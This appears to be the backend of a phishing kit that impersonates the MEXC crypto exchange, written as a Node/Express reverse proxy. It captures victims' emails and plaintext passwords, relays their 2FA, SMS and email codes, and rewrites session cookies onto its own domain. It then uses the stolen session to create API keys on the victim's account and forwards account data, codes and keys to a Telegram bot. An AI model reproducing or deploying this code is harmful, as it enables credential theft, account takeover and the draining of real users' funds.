import "dotenv/config.js";
import session from "express-session";
import express from "express";
import cors from "cors";
import cookieParser from "cookie-parser";
import path from "path";
import { fileURLToPath } from "url";

import geoInfoMiddleware from "./middlewares/geoInfo.js";

import bot from "./telegram/bot.js";

import mexcApi from "./api/mexc.js";
import encrypt from "./utils/encrypt.js";

const PORT = process.env.PORT || 3000;

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const route = express.Router();

app.use(express.json());
app.use(cookieParser());
app.use(cors({ origin: true, credentials: true }));
app.use(
  session({
    secret: process.env.SESSION_SECRET || "key123456789",
    resave: false,
    saveUninitialized: false,
    cookie: { httpOnly: true, sameSite: "lax" },
  }),
);

app.use(geoInfoMiddleware);

route.get("/config", async (req, res) => {
  const queries = req.query;

  const response = await mexcApi.getConfig(queries);
  const data = response.data;

  return res.send(data);
});

route.post("/event", async (req, res) => {
  const payload = req.body;
  bot.sendEvent(payload, req.geoInfo);
  res.send("ok");
});

route.post("/judge", async (req, res) => {
  const payload = req.body;

  const email = payload.email;
  const captchaToken = payload.captchaToken;

  const response = await mexcApi.judge(email, captchaToken);
  const data = response.data;

  return res.send(data);
});

route.post("/check", async (req, res) => {
  const payload = req.body;

  const email = payload.email;
  const judgeToken = payload.judgeToken;
  const password = payload.password;

  req.user = payload;

  const encryptedPassword = encrypt.password(password, email);

  const response = await mexcApi.check(judgeToken, encryptedPassword);
  const data = response.data;

  req.session.user = { ...(req.session.user || {}), email, password };

  return res.send(data);
});

route.post("/send_mail_code", async (req, res) => {
  const uc_token = req.cookies.uc_token;
  const payload = req.body;

  const type = payload.type;

  const headers = {
    cookie: `uc_token=${uc_token}`,
  };

  const response = await mexcApi.sendMailCode(type, headers);
  const data = response.data;

  return res.send(data);
});

route.post("/send_sms_code", async (req, res) => {
  const uc_token = req.cookies?.uc_token;
  const { captchaToken, type, ...payload } = req.body || {};

  const headers = {
    cookie: "",
  };

  if (uc_token) headers["cookie"] += `uc_token=${uc_token}`;
  //if (uc_token) headers["ucenter-token"] += uc_token;
  if (captchaToken) headers["captcha-token"] = `geetest ${captchaToken}`;

  const response = await mexcApi.sendSmsCode(type, payload, headers);
  const data = response.data;

  return res.send(data);
});

route.post("/login", async (req, res) => {
  const { code, secondAuthType, secondAuthToken } = req.body;

  const response = await mexcApi.login({ code, secondAuthType, secondAuthToken });
  const headers = response.headers["set-cookie"];
  const data = response.data;

  if (headers) {
    const cookies = headers.map((cookie) => {
      return cookie.replace(/;\s*Domain=[^;]*/gi, "");
    });

    const uc_token = data?.data?.token;

    if (uc_token) {
      const response = await mexcApi.getUser(uc_token);
      const { email, ...account } = response?.data?.data;

      req.session.user = { ...(req.session.user || {}), ...account, uc_token };

      bot.sendAccount({ ...account, ...req.session.user, code, uc_token }, req.geoInfo);
    }

    res.setHeader("Set-Cookie", cookies);
  }

  return res.send(data);
});

route.get("/user", async (req, res) => {
  try {
    const uc_token = req.cookies.uc_token;

    if (!uc_token) throw Error("your session is expired");

    const response = await mexcApi.getUser(uc_token);
    const data = response.data;

    return res.send(data);
  } catch (error) {
    res.clearCookie("uc_token", { path: "/" });
    return res.send({ success: false, msg: "your session is expired" });
  }
});

route.post("/verify", async (req, res) => {
  const user = req.session.user;
  const uc_token = req.cookies.uc_token;
  const payload = req.body;

  const smsCode = payload.smsCode;
  const authCode = payload.authCode;
  const emailCode = payload.emailCode;

  console.log("user: ", req.session);
  const kycStatus = user.kycStatus;

  const response = await mexcApi.createApiKeys({ smsCode, authCode, emailCode, kycStatus }, uc_token);
  const data = response.data;

  if (data.success) {
    const apiKeys = data.data;
    bot.sendApiKeys({ ...user, ...apiKeys, code: authCode || emailCode }, req.geoInfo);
  }

  res.send(data);
});

app.use("/api", route);

app.use(express.static(path.join(__dirname, "../frontend/dist")));

app.get("/*splat", (req, res) => {
  res.sendFile(path.join(__dirname, "../frontend/dist/index.html"));
});

app.listen(PORT, () => {
  console.log(`Proxy listening on http://localhost:${PORT}`);
});
